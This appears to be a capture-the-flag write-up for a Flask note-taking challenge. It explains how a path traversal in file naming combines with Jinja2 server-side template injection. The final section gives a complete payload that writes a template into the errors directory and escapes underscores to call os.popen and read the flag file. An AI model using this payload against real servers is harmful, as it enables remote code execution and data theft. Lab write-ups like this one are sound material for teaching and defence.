# Given to us the server's files + the actual server's website 

<img width="703" height="340" alt="image" src="https://github.com/user-attachments/assets/a8b935db-6595-4335-9291-fe8195c8757a" />

# Steps:
###  1) Explore the site
     
 <img width="694" height="388" alt="image" src="https://github.com/user-attachments/assets/3817ee1a-00ac-45de-b09f-331aef455c16" />

* 2) Enter input
     <img width="694" height="388" alt="image" src="https://github.com/user-attachments/assets/f66a4bd4-4067-4ce3-b245-baab8cbdbd42" />



### Intuation
Normally on a server, if you can create a file and the reopen it whenever you want, you can inject Malicious code
* So we want to check if we can reopen the 'note' we created named 'amit'
* Conclusion: we can open the file again, meaning the whole file system of the server is open for us.

### 2) Enter bad values into the input to see the outcome 
#### 1)
<img width="477" height="227" alt="image" src="https://github.com/user-attachments/assets/8845ec50-8a14-4064-9cec-79cc05282c17" />
Entered the name of the file previosly created many times.

##### Outcome:
<img width="863" height="423" alt="image" src="https://github.com/user-attachments/assets/2947877f-aa95-4b98-a521-261db45d7842" />

* We can see an error of type => "error: long_content" 
* Our input affected the Length perameter => "length 37506"

#### 2) Trying path traversal 

<img width="863" height="423" alt="image" src="https://github.com/user-attachments/assets/5eee6612-a890-434f-8c2f-d854a1d29216" />


Outcome:

<img width="863" height="423" alt="image" src="https://github.com/user-attachments/assets/90a7013f-b117-4f89-a891-2f06d4f58ce0" />


##### Conclusion
* We can control the error type through the url => "/?error=bad_content" => "/?error=<error type>"
* We can enter ".." or "/" in the input (probably backend rgx)



# Vulnerability sum:
* path traversal
* SSTI (because we can control the contents of the error:long_content, and we can open any files we want on the system, so probably Vulnerability)



# Next: Explore the server's code 

## app.py
<img width="1213" height="611" alt="image" src="https://github.com/user-attachments/assets/1e78e1d4-bc5e-4021-9e84-a12480fa7afb" />

- We can see that the server uses Flask libary. 
- Also we can see that the server sends a POST request(creating a new note for the user) 
- Spotted the rgx that I talked about earlier: ``` if "_" in content or "/" in content:```
- Spotted the cause for "error:long_content" ```if len(content) > 512:``` meaning that we must keep it to 512 chars
- VULN ALERT: we can see that the user can control where the file will be saved, so theoraticly user can save a meliciose file in root!
  ```name = f"static/{url_fix(content[:128])}-{token_urlsafe(8)}.html" ```
  * NOTICE: only the first 128 chars will affect the file path
 


## dockerfile
- the servers directory is on \app => ```WORKDIR /app```
- flag is under directory => ```COPY app.py flag.txt ./```

## templates 
the name templates already hinting that there maybe a SSTI vuln 

### templates/index.html

<img width="1213" height="611" alt="image" src="https://github.com/user-attachments/assets/dda1d0ef-eb47-42ea-99c2-9b748ea04d8c" />
We can very much assume that this is a 'error' template.
Meaning that I can create an error with this template => VULN ALERT.
In addition I can also provide data to the template that will run on the servers side, meaning that I can inject Malicious code
in the line: ```error: {{ error }} ``` the {{}} resembles jjinja2 flask insertion(probably need a RCE) 

## templates/errors/bad_content.html
nothing intresting really
<img width="757" height="114" alt="image" src="https://github.com/user-attachments/assets/629aef0e-6474-4b84-b7b6-a2f71b2456cd" />

## templates/error/long_content.html
* Note: we know that we can use request.args in our future RCE, but nothing more to this error type 
<img width="963" height="121" alt="image" src="https://github.com/user-attachments/assets/f00437de-a2fe-49c9-ae92-b9a50f677bec" />




# VULN CONCLUSION'S
1) path traversal
2) create own error type, and do RCE in the code

# Intuation: Combine the two VULN's, we need to create the error using a path travesal into the templates directory and then inject an RCE into it. 



# UNDERSTANDING THE TRAVERSAL 
first we need to overcome the rgx, so instead of '\' we can use '/' and instead of '_' we need to search for a jinja2 pyload that dosnt consist of '_'.

### Lets create a demo error to see if our theory works:
1) Build the path, needs to be 128 chars for the path
<img width="963" height="121" alt="image" src="https://github.com/user-attachments/assets/efff3e30-68c9-415b-a4f6-c7b2a8d54fac" />

2) RCE - everything after the 128 char is the payload, and because 
<img width="963" height="121" alt="image" src="https://github.com/user-attachments/assets/8ec55de8-c3ec-4b55-958b-eb2f50d15cea" />


```
..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\app\templates\errors\testt{7*7}
```

* NOTE: make sure that the length of the path is 128!


so the right payload is: 
```
..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\app\templates\errors\testtt{7*7}
```






























..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\app\templates\errors\testt{% with a = request["application"]["\x5f\x5fglobals\x5f\x5f"]["\x5f\x5fbuiltins\x5f\x5f"]["\x5f\x5fimport\x5f\x5f"]("os")["popen"]("cat flag-c8f5526c-4122-4578-96de-d7dd27193798.txt")["read"]() %} {{ a }} {% endwith %}
